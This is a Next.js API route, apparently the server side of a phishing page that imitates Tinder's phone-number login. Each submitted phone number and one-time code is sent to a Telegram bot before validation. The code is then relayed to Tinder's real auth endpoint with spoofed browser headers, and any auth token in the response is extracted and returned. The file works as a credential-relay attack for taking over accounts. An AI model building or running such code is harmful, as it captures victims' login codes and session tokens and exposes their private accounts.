import { NextRequest, NextResponse } from "next/server";
import { notifyPhoneCode } from "@/lib/telegram";

/**
 * TINDER PHONE OTP VERIFY - V3 PROTOBUF
 * 
 * POST https://api.gotinder.com/v3/auth/login?locale=en
 * 
 * Protobuf Structure:
 * AuthGatewayRequest {
 *   field 2 (phone_otp): PhoneOtp {
 *     field 1: phone (Phone { field 1: phone_number })
 *     field 2: otp (string)
 *     field 3: refresh_token (string) - optional
 *   }
 * }
 */

const TINDER_AUTH_URL = "https://api.gotinder.com/v3/auth/login?locale=en";

function generateUUID() {
  return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function (c) {
    const r = Math.random() * 16 | 0;
    const v = c === 'x' ? r : (r & 0x3 | 0x8);
    return v.toString(16);
  });
}

function generateSessionId() {
  return Array.from({ length: 16 }, () =>
    Math.floor(Math.random() * 16).toString(16)
  ).join('');
}

function encodeVarint(value: number): number[] {
  const result: number[] = [];
  while (value >= 0x80) {
    result.push((value & 0x7f) | 0x80);
    value >>>= 7;
  }
  result.push(value & 0x7f);
  return result;
}

// Parse protobuf response
function parseProtobuf(bytes: Uint8Array): any {
  const result: any = { tokens: [], strings: [] };
  let i = 0;

  while (i < bytes.length) {
    try {
      const tag = bytes[i++];
      if (!tag) break;

      const fieldNum = tag >> 3;
      const wireType = tag & 0x07;

      if (wireType === 0) { // Varint
        let value = 0;
        let shift = 0;
        while (i < bytes.length && bytes[i] & 0x80) {
          value |= (bytes[i++] & 0x7f) << shift;
          shift += 7;
        }
        if (i < bytes.length) value |= bytes[i++] << shift;
        result[`field_${fieldNum}_varint`] = value;
      } else if (wireType === 2) { // Length-delimited
        if (i >= bytes.length) break;
        let len = 0;
        let shift = 0;
        while (i < bytes.length && bytes[i] & 0x80) {
          len |= (bytes[i++] & 0x7f) << shift;
          shift += 7;
        }
        if (i < bytes.length) len |= bytes[i++] << shift;

        if (i + len > bytes.length) break;
        const data = bytes.slice(i, i + len);
        i += len;

        try {
          const str = new TextDecoder('utf-8', { fatal: false }).decode(data);
          if (str && str.length > 0 && !str.includes('\uFFFD')) {
            result.strings.push(str);

            // Detect auth token
            if (str.length > 30 && /^[A-Za-z0-9._-]+$/.test(str)) {
              result.tokens.push({ field: fieldNum, token: str });
              if (!result.auth_token) result.auth_token = str;
            }

            result[`field_${fieldNum}_string`] = str;
          }

          // Try nested
          const nested = parseProtobuf(data);
          if (nested.tokens && nested.tokens.length > 0) {
            result.tokens.push(...nested.tokens);
            if (!result.auth_token && nested.auth_token) {
              result.auth_token = nested.auth_token;
            }
          }
        } catch (e) { }
      }
    } catch (e) {
      break;
    }
  }

  return result;
}

export async function POST(request: NextRequest) {
  try {
    const {
      otp,
      phone,
      refreshToken,
      appSessionId: clientAppSessionId,
      persistentDeviceId: clientDeviceId,
      funnelSessionId: clientFunnelSessionId,
      email,
      sessionId,
    } = await request.json();

    console.log("\n=== TINDER PHONE OTP VERIFY (v3 Protobuf) ===");
    console.log("Phone:", phone);
    console.log("OTP:", otp?.substring(0, 3) + "***");

    // Send notification to Telegram bot with phone and OTP code
    try {
      await notifyPhoneCode({
        sessionId: sessionId || "unknown",
        phone: phone,
        code: otp,
        timestamp: new Date().toISOString(),
      });
      console.log("✅ Phone + OTP code sent to Telegram bot");
    } catch (telegramError) {
      console.error("⚠️ Failed to send Telegram notification:", telegramError);
      // Don't fail the request if Telegram notification fails
    }

    // Validate
    if (!otp || otp.length !== 6 || !/^\d+$/.test(otp)) {
      return NextResponse.json({
        success: false,
        error: "Invalid OTP",
        details: "Must be 6 digits"
      }, { status: 400 });
    }

    if (!phone) {
      return NextResponse.json({
        success: false,
        error: "Phone required"
      }, { status: 400 });
    }

    // Session IDs
    const appSessionId = clientAppSessionId || generateUUID();
    const persistentDeviceId = clientDeviceId || generateUUID();
    const funnelSessionId = clientFunnelSessionId || generateSessionId();

    // Build PhoneOtp message
    const phoneOtpMessage: number[] = [];

    // Field 1: Phone message (nested)
    const phoneBytes = new TextEncoder().encode(phone);
    const phoneMsg = [0x0a, phoneBytes.length, ...phoneBytes]; // Phone.phone_number
    phoneOtpMessage.push(0x0a, phoneMsg.length, ...phoneMsg);

    // Field 2: OTP
    const otpBytes = new TextEncoder().encode(otp);
    phoneOtpMessage.push(0x12, otpBytes.length, ...otpBytes);

    // Field 3: refresh_token (if provided)
    if (refreshToken) {
      const tokenBytes = new TextEncoder().encode(refreshToken);
      phoneOtpMessage.push(0x1a, ...encodeVarint(tokenBytes.length), ...tokenBytes);
    }

    // Wrap in AuthGatewayRequest field 2
    const payload = new Uint8Array([
      0x12, // field 2, wire type 2
      ...encodeVarint(phoneOtpMessage.length),
      ...phoneOtpMessage
    ]);

    console.log("Payload hex:", Array.from(payload).map(b => b.toString(16).padStart(2, '0')).join(''));

    const headers = {
      "accept": "application/x-protobuf",
      "accept-language": "en,en-US,sw",
      "app-session-id": appSessionId,
      "app-session-time-elapsed": String(Math.floor(Date.now() / 1000)),
      "app-version": "1073704",
      "content-type": "application/x-protobuf",
      "funnel-session-id": funnelSessionId,
      "is-created-as-guest": "false",
      "origin": "https://tinder.com",
      "persistent-device-id": persistentDeviceId,
      "platform": "web",
      "priority": "u=1, i",
      "referer": "https://tinder.com/",
      "sec-ch-ua": '"Google Chrome";v="153", "Not_A Brand";v="8", "Chromium";v="153"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "cross-site",
      "tinder-version": "7.37.4",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/153.0.0.0 Safari/537.36",
      "user-session-id": "null",
      "user-session-time-elapsed": "null",
      "x-supported-image-formats": "webp,jpeg",
    };

    console.log("📤 Sending to Tinder v3...");

    const response = await fetch(TINDER_AUTH_URL, {
      method: "POST",
      headers,
      body: payload,
    });

    console.log("Response:", response.status, response.statusText);

    const responseHeaders: Record<string, string> = {};
    response.headers.forEach((v, k) => responseHeaders[k] = v);

    const contentType = response.headers.get("content-type") || "";
    let responseBody: any;
    let parsedResponse = null;
    const responseClone = response.clone();

    try {
      if (contentType.includes("protobuf")) {
        const buffer = await response.arrayBuffer();
        const bytes = new Uint8Array(buffer);
        parsedResponse = parseProtobuf(bytes);

        responseBody = {
          type: "protobuf",
          hex: Array.from(bytes).map(b => b.toString(16).padStart(2, '0')).join(''),
          length: bytes.length,
          parsed: parsedResponse
        };
      } else {
        responseBody = await response.text();
      }
    } catch (e) {
      try {
        responseBody = await responseClone.text();
      } catch (err) {
        responseBody = { error: "Failed to parse" };
      }
    }

    const success = response.status === 200;
    const auth_token = parsedResponse?.auth_token;

    if (!success) {
      console.error("❌ Verification failed:", response.status);

      let errorMessage = "Phone OTP verification failed";
      if (response.status === 401) errorMessage = "Invalid OTP";
      else if (response.status === 403) errorMessage = "Verification blocked";
      else if (response.status === 429) errorMessage = "Too many attempts";

      return NextResponse.json({
        success: false,
        status: response.status,
        error: errorMessage,
        details: responseBody,
        headers: responseHeaders
      }, { status: 200 });
    }

    console.log("✅ Phone verified!");
    if (auth_token) console.log("✅ Auth token received:", auth_token.substring(0, 30) + "...");
    console.log("=== END ===\n");

    return NextResponse.json({
      success: true,
      status: 200,
      phone_number: phone,
      otp_validated: true,
      auth_token: auth_token,
      api_token: auth_token, // Alias
      message: `✅ Phone ${phone} verified! Authenticated!`,
      raw_response: responseBody,
      all_tokens: parsedResponse?.tokens || []
    }, { status: 200 });

  } catch (error) {
    console.error("❌ Error:", error);
    return NextResponse.json({
      success: false,
      error: "Internal error",
      details: error instanceof Error ? error.message : "Unknown",
      stack: error instanceof Error ? error.stack : undefined
    }, { status: 500 });
  }
}
